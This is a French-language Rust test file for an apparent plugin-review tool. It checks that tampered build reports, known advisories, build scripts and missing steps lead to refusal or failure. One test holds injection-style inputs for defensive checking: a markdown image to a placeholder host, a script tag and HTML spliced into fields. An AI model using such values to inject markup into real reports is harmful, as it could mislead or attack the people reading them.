    assert!(md.contains("Refusé, règle 2") && md.contains("Refused, rule 2"), "{md}");
    assert!(!md.contains(SHA), "{md}");
    // Une seule machine y arrive : la construction dépend d'autre chose que du code.
    let rate = r#"{"schema":1,"construit":false,"etape":"construction"}"#;
    assert_eq!(repondre(Some(DEPOT), Some(SANS_FAILLE), Some(&a), Some(rate)).0, 1);
    let (code, md, _) = repondre(Some(DEPOT), Some(SANS_FAILLE), Some(rate), Some(rate));
    assert_eq!(code, 1);
    assert!(md.contains("ne se construit pas"), "{md}");
}

#[test]
fn un_rapport_trafique_ne_montre_rien_de_ce_qu_il_dit() {
    let bon = construit(SHA);
    let marque = "MARQUE";
    for (quoi, faux) in [
        ("identifiant", bon.replace("mon-plugin", "![MARQUE](https://exemple.invalid/x.png)")),
        ("autre plugin", bon.replace("mon-plugin", "autre-MARQUE")),
        ("mention", bon.replace("1.0.0", "@MARQUE")),
        ("empreinte", bon.replace(SHA, &format!("{}`<b>MARQUE</b>", &SHA[..47]))),
        ("champ de plus", bon.replace("\"taille\"", "\"message\":\"MARQUE\",\"taille\"")),
        ("champ en double", bon.replace("\"taille\"", "\"id\":\"mon-plugin\",\"taille\"")),
        ("taille", bon.replace("2048", "99999999999")),
        ("étape", r#"{"schema":1,"construit":false,"etape":"MARQUE"}"#.to_owned()),
        ("trop long", format!("{bon}{}", " ".repeat(5000))),
        ("pas du JSON", "<script>MARQUE</script>".to_owned()),
    ] {
        // Les DEUX machines ont fait tourner ce code : elles peuvent mentir pareil.
        let (code, md, err) = repondre(Some(DEPOT), Some(SANS_FAILLE), Some(&faux), Some(&faux));
        assert_eq!(code, 1, "{quoi} : {md}{err}");
        assert!(!md.contains(marque) && !err.contains(marque), "{quoi} : {md}");
        assert!(md.contains("un rapport que je ne peux pas croire"), "{quoi} : {md}");
    }
}

#[test]
fn une_faille_connue_est_refusee_par_la_regle_4() {
    let r = construit(SHA);
    let (code, md, _) =
        repondre(Some(DEPOT), Some(r#"{"avis":["RUSTSEC-2026-0001","RUSTSEC-2026-0001"]}"#), Some(&r), Some(&r));
    assert_eq!(code, 1);
    assert!(md.contains("règle 4") && md.contains("`RUSTSEC-2026-0001`"), "{md}");
    let (code, md, _) = repondre(Some(DEPOT), Some(r#"{"avis":["@quelqu-un"]}"#), Some(&r), Some(&r));
    assert_eq!(code, 3, "nos propres documents cassés sont une panne, pas un refus");
    assert!(md.contains("Pas de réponse") && !md.contains("quelqu"), "{md}");
}

#[test]
fn une_etape_muette_ne_vaut_jamais_un_accord() {
    let r = construit(SHA);
    for (quoi, (code, md, _)) in [
        ("dépôt", repondre(None, Some(SANS_FAILLE), Some(&r), Some(&r))),
        ("failles", repondre(Some(DEPOT), None, Some(&r), Some(&r))),
        ("failles vides", repondre(Some(DEPOT), Some("\n"), Some(&r), Some(&r))),
        ("première machine", repondre(Some(DEPOT), Some(SANS_FAILLE), None, Some(&r))),
        ("seconde machine", repondre(Some(DEPOT), Some(SANS_FAILLE), Some(&r), Some(""))),
    ] {
        assert_eq!(code, 3, "{quoi}");
        assert!(md.contains("Pas de réponse") && !md.contains("passés"), "{quoi} : {md}");
    }
}

#[test]
fn un_refus_du_depot_se_relit_et_une_phrase_retouchee_non() {
    let f = Faux::nouveau();
    f.ecrire("build.rs", "x");
    let (_, d) = f.juger();
    let (code, md, _) = repondre(Some(&d.to_string()), None, None, None);
    assert_eq!(code, 1);
    assert!(md.contains("Refusé, règle 3") && md.contains("`build.rs`"), "{md}");
    let retouche = d.to_string().replace("sous-module", "https://exemple.invalid");
    assert_eq!(repondre(Some(&retouche), None, None, None).0, 3);
}

#[test]
fn une_construction_verrouillee_part_de_zero() {
    let f = Faux::nouveau();
    std::fs::create_dir(f.depot.join("target")).unwrap();
    let rapport = f.j.chemin.join("rapport.json");
    let (code, _, err) = lancer(&["build", texte(&f.depot), "--locked", "--rapport", texte(&rapport)]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("part de zéro") && !rapport.exists(), "{err}");
}
